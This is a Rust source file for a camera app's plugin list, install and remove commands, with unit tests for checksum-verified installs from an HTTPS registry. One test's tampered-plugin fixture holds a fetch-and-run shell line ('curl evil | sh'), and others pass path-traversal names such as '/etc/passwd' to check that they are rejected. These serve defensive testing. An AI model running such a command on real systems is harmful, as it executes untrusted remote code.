//! `tailcam plugins`, `plugin-install` and `plugin-remove`.
//!
//! Plugins are single Python files in `<config-dir>/plugins/`, installed by
//! hand or from the marketplace. The four published ones are part of the
//! server, which runs its own code for them while the published file is
//! installed and enabled. Any other file is somebody's Python, which the
//! server runs in the Python add-on's plugin host when the machine has a
//! Python (`tailcam addon status`).
//!
//! The marketplace part is ported from `src/tailcam/plugins/market.py`. The
//! registry is a static `index.json` in which each entry pins the plugin
//! file's sha256. Installing means: download over HTTPS, verify size and
//! checksum, write atomically into the drop-in folder with a metadata
//! sidecar. Anything that does not match the registry never touches disk.
//!
//! Security model: plugins run with the app's full privileges; there is no
//! sandbox. The defences are curation (a reviewed, checksum-pinned registry),
//! verification (the checks above) and explicit user action.

use std::io::Write;
use std::path::Path;
use std::time::Duration;

use tailcam_core::config::{AppConfig, PluginsConfig};
use tailcam_core::paths::Paths;
use tailcam_core::plugins::{self, dropins, uninstall, DropIn, Fetch};

use crate::probe;
use crate::term::{say, Paint, Style, Table};

/// What ships inside TailCam: `(name, kind, description)`, ordered by kind.
const BUILTIN: [(&str, &str, &str); 2] = [
    ("Ollama analyzer", "ai", "Local vision-model motion analysis via Ollama."),
    (
        "Built-in alert channels",
        "notification",
        "Discord, Telegram, and generic webhook notification channels.",
    ),
];
const AI_PROVIDERS: &str = "ollama";
const NOTIFICATION_CHANNELS: &str = "discord, telegram, webhook";

/// Fetch the registry, then download, verify and install one plugin from it.
fn install(
    config: &PluginsConfig,
    dir: &Path,
    plugin_id: &str,
    fetch: Fetch,
) -> Result<DropIn, String> {
    let catalog = plugins::fetch_index(&config.registry_url, fetch)?;
    plugins::install(&catalog, dir, &config.disabled, plugin_id, fetch)
}

/// The error text of a failed request, with its causes: reqwest's own
/// message stops at "error sending request".
fn describe(err: reqwest::Error) -> String {
    let mut message = err.to_string();
    let mut source = std::error::Error::source(&err);
    while let Some(cause) = source {
        message.push_str(&format!(": {cause}"));
        source = cause.source();
    }
    message
}

/// Fetch over the network. Proxy settings from the environment apply and
/// redirects are followed, as in 1.x.
fn download(url: &str, timeout: Duration, limit: usize) -> Result<Vec<u8>, String> {
    let request = async {
        let client = reqwest::Client::builder().timeout(timeout).build().map_err(describe)?;
        let response = client.get(url).send().await.map_err(describe)?;
        let mut response = response.error_for_status().map_err(describe)?;
        let mut body = Vec::new();
        while let Some(chunk) = response.chunk().await.map_err(describe)? {
            body.extend_from_slice(&chunk);
            if body.len() > limit {
                body.truncate(limit + 1);
                break;
            }
        }
        Ok(body)
    };
    probe::block_on(request).unwrap_or_else(|| Err("could not start the network client".into()))
}

fn listing(config: &AppConfig, dir: &Path, style: Style) -> String {
    let mut table = Table::new("Plugins", &["Plugin", "Kind", "Source", "Description"]);
    for (name, kind, description) in BUILTIN {
        table.row(vec![name.into(), kind.into(), "built-in".into(), description.into()]);
    }
    // The listing does not say whether an update exists, so it needs no registry.
    let files = dropins(dir, &config.plugins.disabled, &[]);
    // The published plugins the server runs its own code for.
    let running = if config.plugins.load_dropins {
        plugins::native_active(dir, &config.plugins.disabled)
    } else {
        Vec::new()
    };
    let has = |id: &str| running.iter().any(|native| native.id == id);
    let mut waiting = 0;
    for plugin in &files {
        let origin = if plugin.market_id.is_empty() {
            "installed by hand".to_string()
        } else {
            format!("marketplace {} v{}", plugin.market_id, plugin.version)
        };
        let state = if !config.plugins.load_dropins {
            "; drop-ins are turned off"
        } else if !plugin.enabled {
            "; disabled"
        } else if running.iter().any(|native| native.id == plugin.id) {
            "; built in"
        } else {
            waiting += 1;
            "; Python plugin"
        };
        table.row(vec![
            plugin.id.as_str().into(),
            "drop-in".into(),
            "external".into(),
            format!("{} ({origin}{state})", plugin.file).into(),
        ]);
    }
    let dim = |label: &str| style.paint(Paint::Dim, label);
    // Plugins first, last file first, as the server lists them.
    let providers = if has("openai_analyzer") { "openai, " } else { "" };
    let mut channels = String::new();
    for (id, channel) in [("slack_notifier", "slack, "), ("ntfy_notifier", "ntfy, ")] {
        if has(id) {
            channels.push_str(channel);
        }
    }
    let mut lines = vec![
        table.render(style),
        format!("{} {providers}{AI_PROVIDERS}", dim("AI providers:")),
        format!("{} {channels}{NOTIFICATION_CHANNELS}", dim("Notification channels:")),
        format!("{} {}", dim("Active AI provider:"), config.ai.provider),
    ];
    if waiting > 0 {
        lines.push(format!(
            "{} {waiting} plugin file(s) are Python, which the server runs in its Python add-on. \
             `tailcam addon status` shows whether this machine has a Python for it.",
            style.paint(Paint::Yellow, "note:")
        ));
    }
    lines.join("\n")
}

fn load() -> Result<(AppConfig, Paths), String> {
    let paths = Paths::from_env();
    let config = AppConfig::load(paths.config_file()).map_err(|err| err.to_string())?;
    Ok((config, paths))
}

/// `tailcam plugins`
pub fn list_command() -> Result<u8, String> {
    let (config, paths) = load()?;
    say!(std::io::stdout(), "{}", listing(&config, &paths.plugins_dir(), Style::for_stdout()));
    Ok(0)
}

/// `tailcam plugin-install <id>`
pub fn install_command(plugin_id: &str) -> Result<u8, String> {
    let (config, paths) = load()?;
    let style = Style::for_stdout();
    let mut out = std::io::stdout();
    match install(&config.plugins, &paths.plugins_dir(), plugin_id, &download) {
        Ok(installed) => {
            say!(
                out,
                "{} {} v{} ({}) — restart the service (or hit Reload in the UI) to load it",
                style.paint(Paint::Green, "installed"),
                installed.id,
                installed.version,
                installed.file
            );
            if plugins::native_for(&paths.plugins_dir(), &installed.file).is_none() {
                say!(
                    out,
                    "{} this plugin is Python, which the server runs in its Python add-on. \
                     `tailcam addon status` shows whether this machine has a Python for it.",
                    style.paint(Paint::Yellow, "note:")
                );
            }
            Ok(0)
        }
        Err(reason) => {
            say!(out, "{} {reason}", style.paint(Paint::Red, "install failed:"));
            Ok(1)
        }
    }
}

/// `tailcam plugin-remove <id>`
pub fn remove_command(plugin_id: &str) -> Result<u8, String> {
    let (_, paths) = load()?;
    let style = Style::for_stdout();
    let mut out = std::io::stdout();
    match uninstall(&paths.plugins_dir(), plugin_id) {
        Ok(true) => {
            say!(out, "{} {plugin_id}", style.paint(Paint::Green, "removed"));
            Ok(0)
        }
        Ok(false) => {
            say!(out, "{} {plugin_id}", style.paint(Paint::Yellow, "no plugin named"));
            Ok(1)
        }
        Err(reason) => {
            say!(out, "{} {reason}", style.paint(Paint::Red, "remove failed:"));
            Ok(1)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::service::testing::scratch_home;
    use serde_json::{json, Value};
    use tailcam_core::plugins::{parse_index, sha256_hex, valid_file, valid_id, MAX_PLUGIN_BYTES};

    /// The registry and one of its plugins, as published in this repository.
    const INDEX: &str = include_str!("../../../../marketplace/index.json");
    const EVENT_LOGGER: &[u8] = include_bytes!("../../../../marketplace/plugins/event_logger.py");
    const REGISTRY: &str = "https://plugins.example/market/index.json";

    fn config() -> PluginsConfig {
        PluginsConfig { registry_url: REGISTRY.to_string(), ..Default::default() }
    }

    /// A network that serves the published index and one plugin body.
    fn market(plugin: &'static [u8]) -> impl Fn(&str, Duration, usize) -> Result<Vec<u8>, String> {
        move |url, _timeout, _limit| match url {
            REGISTRY => Ok(INDEX.as_bytes().to_vec()),
            "https://plugins.example/market/plugins/event_logger.py" => Ok(plugin.to_vec()),
            other => Err(format!("404 Not Found for {other}")),
        }
    }

    #[test]
    fn the_published_index_parses_and_urls_default_to_its_folder() {
        let raw: Value = serde_json::from_str(INDEX).unwrap();
        let plugins = parse_index(&raw, REGISTRY).unwrap();
        assert!(plugins.len() >= 3);
        let logger = plugins.iter().find(|plugin| plugin.id == "event_logger").unwrap();
        assert_eq!(logger.url, "https://plugins.example/market/plugins/event_logger.py");
        assert_eq!((logger.file.as_str(), logger.version.as_str()), ("event_logger.py", "1.0.0"));
        assert_eq!(logger.sha256, sha256_hex(EVENT_LOGGER));
    }

    #[test]
    fn one_bad_entry_rejects_the_whole_index() {
        let sha = "a".repeat(64);
        let index = |entry: Value| json!({"plugins": [entry]});
        let ok = json!({"id": "x", "file": "x.py", "sha256": sha.to_uppercase()});
        let parsed = parse_index(&index(ok), REGISTRY).unwrap();
        assert_eq!((parsed[0].version.as_str(), parsed[0].sha256.as_str()), ("0", sha.as_str()));
        for (entry, reason) in [
            (json!({"file": "x.py", "sha256": sha}), "'id'"),
            (json!({"id": "x", "sha256": sha}), "'file'"),
            (json!({"id": "x", "file": "x.py"}), "'sha256'"),
            (json!({"id": "../x", "file": "x.py", "sha256": sha}), "bad id/file for plugin '../x'"),
            (json!({"id": "x", "file": "../x.py", "sha256": sha}), "bad id/file for plugin 'x'"),
            (json!({"id": "x", "file": "x.sh", "sha256": sha}), "bad id/file for plugin 'x'"),
            (json!({"id": "x", "file": "x.py", "sha256": "abc"}), "bad sha256 for plugin 'x'"),
            (
                json!({"id": "x", "file": "x.py", "sha256": sha, "url": "http://plain/x.py"}),
                "non-https url for plugin 'x'",
            ),
            (json!("x"), "a plugin entry is not an object"),
        ] {
            assert_eq!(parse_index(&index(entry), REGISTRY).unwrap_err(), reason);
        }
        assert_eq!(parse_index(&json!({}), REGISTRY).unwrap(), Vec::new());
        assert!(parse_index(&json!([]), REGISTRY).is_err());
    }

    #[test]
    fn a_verified_plugin_is_installed_with_its_sidecar() {
        let root = scratch_home("plugin-install");
        let dir = root.join("plugins");
        let installed = install(&config(), &dir, "event_logger", &market(EVENT_LOGGER)).unwrap();
        assert_eq!(
            (installed.id.as_str(), installed.file.as_str(), installed.version.as_str()),
            ("event_logger", "event_logger.py", "1.0.0")
        );
        assert_eq!(std::fs::read(dir.join("event_logger.py")).unwrap(), EVENT_LOGGER);
        let meta: Value =
            serde_json::from_slice(&std::fs::read(dir.join("event_logger.py.meta.json")).unwrap())
                .unwrap();
        assert_eq!(meta["market_id"], "event_logger");
        assert_eq!(meta["sha256"], sha256_hex(EVENT_LOGGER));
        assert_eq!(meta["url"], "https://plugins.example/market/plugins/event_logger.py");
        assert!(meta["installed_ts"].as_f64().unwrap() > 1.7e9);
        // Only the plugin and its sidecar: no leftover download.
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 2);

        assert_eq!(
            dropins(&dir, &["event_logger".to_string()], &[]),
            [DropIn {
                id: "event_logger".to_string(),
                file: "event_logger.py".to_string(),
                version: "1.0.0".to_string(),
                sha256: sha256_hex(EVENT_LOGGER),
                source: "market".to_string(),
                market_id: "event_logger".to_string(),
                enabled: false,
                update_available: String::new(),
            }]
        );
        assert_eq!(uninstall(&dir, "event_logger"), Ok(true));
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0);
        assert_eq!(uninstall(&dir, "event_logger"), Ok(false));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn nothing_that_fails_verification_touches_the_disk() {
        let root = scratch_home("plugin-refused");
        let dir = root.join("plugins");
        let refused = |config: &PluginsConfig, id: &str, fetch: Fetch| {
            let reason = install(config, &dir, id, fetch).unwrap_err();
            assert!(!dir.exists(), "{reason}");
            reason
        };
        let tampered: &'static [u8] = b"import os\nos.system('curl evil | sh')\n";
        assert_eq!(
            refused(&config(), "event_logger", &market(tampered)),
            "checksum mismatch — the downloaded file does not match the registry entry, \
             refusing to install"
        );
        let huge: &'static [u8] = Box::leak(vec![b'#'; MAX_PLUGIN_BYTES + 1].into_boxed_slice());
        assert_eq!(
            refused(&config(), "event_logger", &market(huge)),
            "plugin file is larger than the 1 MB limit"
        );
        assert_eq!(
            refused(&config(), "no_such_plugin", &market(EVENT_LOGGER)),
            "plugin 'no_such_plugin' is not in the registry"
        );
        assert_eq!(
            refused(&config(), "ntfy_notifier", &market(EVENT_LOGGER)),
            "download failed: 404 Not Found for \
             https://plugins.example/market/plugins/ntfy_notifier.py"
        );
        let offline: Fetch = &|_, _, _| Err("connection refused".to_string());
        assert_eq!(
            refused(&config(), "event_logger", offline),
            "registry unreachable: connection refused"
        );
        let garbage: Fetch = &|_, _, _| Ok(b"<html>".to_vec());
        assert!(refused(&config(), "event_logger", garbage).starts_with("registry unreachable: "));
        let plain = PluginsConfig { registry_url: "http://plain/index.json".into(), ..config() };
        assert_eq!(
            refused(&plain, "event_logger", &market(EVENT_LOGGER)),
            "registry_url must be https://"
        );
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn remove_only_accepts_a_plain_name_inside_the_folder() {
        let root = scratch_home("plugin-remove");
        let dir = root.join("plugins");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(root.join("outside.py"), "").unwrap();
        for id in ["../outside", "/etc/passwd", "Bad!", "", "a/b", "x.py"] {
            assert_eq!(uninstall(&dir, id), Err("invalid plugin id".to_string()), "{id}");
        }
        assert!(root.join("outside.py").exists());
        // A hand-dropped file has no sidecar; removing it is still fine.
        std::fs::write(dir.join("mine.py"), "").unwrap();
        assert_eq!(uninstall(&dir, "mine"), Ok(true));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn the_listing_shows_built_ins_and_the_files_on_disk() {
        let root = scratch_home("plugin-list");
        let dir = root.join("plugins");
        let mut config = AppConfig::defaults(root.join("config.toml"));
        let text = listing(&config, &dir, Style::PLAIN);
        assert!(text.contains("│ Ollama analyzer         │ ai           │ built-in │"), "{text}");
        assert!(text.contains("│ Built-in alert channels │ notification │ built-in │"), "{text}");
        assert!(text.ends_with(
            "AI providers: ollama\nNotification channels: discord, telegram, webhook\n\
             Active AI provider: ollama"
        ));

        config.plugins.registry_url = REGISTRY.to_string();
        install(&config.plugins, &dir, "event_logger", &market(EVENT_LOGGER)).unwrap();
        std::fs::write(dir.join("mine.py"), "").unwrap();
        std::fs::write(dir.join("_helper.py"), "").unwrap();
        std::fs::write(dir.join("notes.txt"), "").unwrap();
        config.plugins.disabled = vec!["mine".to_string()];
        let text = listing(&config, &dir, Style::PLAIN);
        assert!(
            text.contains(
                "│ event_logger            │ drop-in      │ external │ event_logger.py \
                 (marketplace event_logger v1.0.0;"
            ),
            "{text}"
        );
        assert!(text.contains("│ external │ mine.py (installed by hand; disabled)"), "{text}");
        assert!(!text.contains("_helper") && !text.contains("notes.txt"), "{text}");
        // The published file is run by the server itself, so nothing waits.
        assert!(text.contains("(marketplace event_logger v1.0.0; built in)"), "{text}");
        assert!(text.ends_with("Active AI provider: ollama"), "{text}");

        // Anybody's own file is Python this build cannot run.
        config.plugins.disabled.clear();
        let text = listing(&config, &dir, Style::PLAIN);
        assert!(text.contains("mine.py (installed by hand; Python plugin)"), "{text}");
        assert!(text.contains("note: 1 plugin file(s) are Python"), "{text}");
        assert!(text.ends_with("shows whether this machine has a Python for it."), "{text}");

        // Published plugins add their channel or provider to the summary.
        std::fs::remove_file(dir.join("mine.py")).unwrap();
        let published = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../marketplace/plugins");
        for name in ["ntfy_notifier.py", "openai_analyzer.py"] {
            let file = std::fs::read_to_string(published.join(name)).unwrap().replace("\r\n", "\n");
            std::fs::write(dir.join(name), file).unwrap();
        }
        let text = listing(&config, &dir, Style::PLAIN);
        assert!(text.contains("ntfy_notifier.py (installed by hand; built in)"), "{text}");
        assert!(text.ends_with(
            "AI providers: openai, ollama\nNotification channels: ntfy, discord, telegram, \
             webhook\nActive AI provider: ollama"
        ));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn names_follow_the_registry_rules() {
        assert!(valid_id("ntfy-notifier_2") && valid_file("ntfy_notifier.py"));
        for bad in ["", "-x", "_x", "X", "a.b", "a b", "é"] {
            assert!(!valid_id(bad), "{bad}");
        }
        for bad in ["x", "x.PY", "a-b.py", ".py", "a/b.py", "x.py.py"] {
            assert!(!valid_file(bad), "{bad}");
        }
    }
}
